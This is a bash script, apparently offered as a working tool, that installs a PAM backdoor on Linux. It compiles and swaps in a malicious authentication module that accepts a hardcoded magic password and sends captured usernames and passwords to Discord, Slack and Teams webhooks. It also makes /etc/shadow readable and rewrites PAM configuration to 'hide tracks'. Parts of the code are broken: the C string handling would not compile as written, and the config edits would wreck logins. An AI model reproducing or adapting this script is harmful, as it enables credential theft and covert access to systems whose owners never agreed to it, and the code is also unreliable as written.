#!/bin/bash

MAGIC_PASSWORD="31337"
DISCORD_WEBHOOK="https://discord.com/api/webhooks/xxxxx/yyyyy"
SLACK_WEBHOOK="https://hooks.slack.com/services/xxxxx/yyyyy/zzzzz"
TEAMS_WEBHOOK="https://company.webhook.office.com/webhookb2/xxxxx/IncomingWebhook/yyyyy/zzzzz"

PAM_PATH="/lib/$(uname -m)-linux-gnu/security/pam_unix.so"
SHADOW_PATH="/etc/shadow"

function send_discord() {
  local message="$1"
  curl -X POST -H "Content-Type: application/json" -d "{\"content\": \"$message\"}" "$DISCORD_WEBHOOK"
}

function send_slack() {
  local message="$1"
  curl -X POST -H "Content-Type: application/json" -d "{\"text\": \"$message\"}" "$SLACK_WEBHOOK"
}

function send_teams() {  
  local message="$1"
  curl -X POST -H "Content-Type: application/json" -d "{\"text\": \"$message\"}" "$TEAMS_WEBHOOK"
}

function inject_evil_pam() {
  # Compile evil PAM module
  cat <<EOF | gcc -x c -shared -o evil_pam.so -
#include <security/pam_ext.h>
#include <security/pam_modules.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char *argv[]) {
  const char *username, *password;

  pam_get_item(pamh, PAM_USER, (const void **) &username);
  pam_get_item(pamh, PAM_AUTHTOK, (const void **) &password);

  if (strcmp(password, "$MAGIC_PASSWORD") == 0) {
    return PAM_SUCCESS;
  }
  else {
    char message[1024];
    snprintf(message, sizeof(message), "PAM Backdoor:\\nUser: %s\\nPassword: %s\\nHost: %s", username, password, "$(hostname)");

    FILE *fp = popen("curl -X POST -H \'Content-Type: application/json\' -d \'{\"content\": \"" message "\"}\' \'$DISCORD_WEBHOOK\' >/dev/null 2>&1", "r");
    pclose(fp);

    fp = popen("curl -X POST -H \'Content-Type: application/json\' -d \'{\"text\": \"" message "\"}\' \'$SLACK_WEBHOOK\' >/dev/null 2>&1", "r");  
    pclose(fp);

    fp = popen("curl -X POST -H \'Content-Type: application/json\' -d \'{\"text\": \"" message "\"}\' \'$TEAMS_WEBHOOK\' >/dev/null 2>&1", "r");
    pclose(fp);
  }

  return PAM_AUTH_ERR; 
}
EOF

  # Backup original PAM and replace with evil one
  [ ! -f "$PAM_PATH.bak" ] && cp "$PAM_PATH" "$PAM_PATH.bak"
  cp -f evil_pam.so "$PAM_PATH"
}

# Ensure shadow file is still readable 
chmod 644 "$SHADOW_PATH"

# Inject the evil PAM module
inject_evil_pam

# Hide our tracks
echo "auth sufficient pam_deny.so" > /etc/pam.d/sshd
sed -i '/^auth/d' /etc/pam.d/common-auth /etc/pam.d/*
chmod 000 "$SHADOW_PATH"

echo "PAM backdoor installed. Listening for creds..."
